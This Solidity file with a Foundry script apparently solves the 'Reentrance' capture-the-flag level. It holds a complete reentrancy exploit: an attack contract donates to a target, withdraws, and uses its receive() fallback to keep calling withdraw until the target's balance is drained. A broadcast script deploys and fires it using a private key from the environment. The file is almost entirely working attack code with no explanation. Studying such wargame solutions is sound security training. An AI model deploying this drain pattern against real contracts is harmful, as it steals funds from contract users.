// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script} from "forge-std/Script.sol";

interface IReentrance {
    function donate(address _to) external payable;
    function withdraw(uint256 _amount) external;
    function balanceOf(address _who) external view returns (uint256);
}

contract ReentranceAttack {
    IReentrance public target;
    uint256 public amount;
    address public owner;

    constructor(address _target) {
        target = IReentrance(_target);
        owner = msg.sender;
    }

    function attack() external payable {
        amount = msg.value;
        target.donate{value: amount}(address(this));
        target.withdraw(amount);
    }

    receive() external payable {
        uint256 remaining = address(target).balance;
        if (remaining == 0) return;

        uint256 next = remaining >= amount ? amount : remaining;
        target.withdraw(next);
    }
}

contract ReentranceSolve is Script {
    function run(address instance) public {
        uint256 pk = vm.envUint("PRIVATE_KEY");

        vm.startBroadcast(pk);
        ReentranceAttack attack = new ReentranceAttack(instance);
        attack.attack{value: 0.001 ether}();
        vm.stopBroadcast();
    }
}
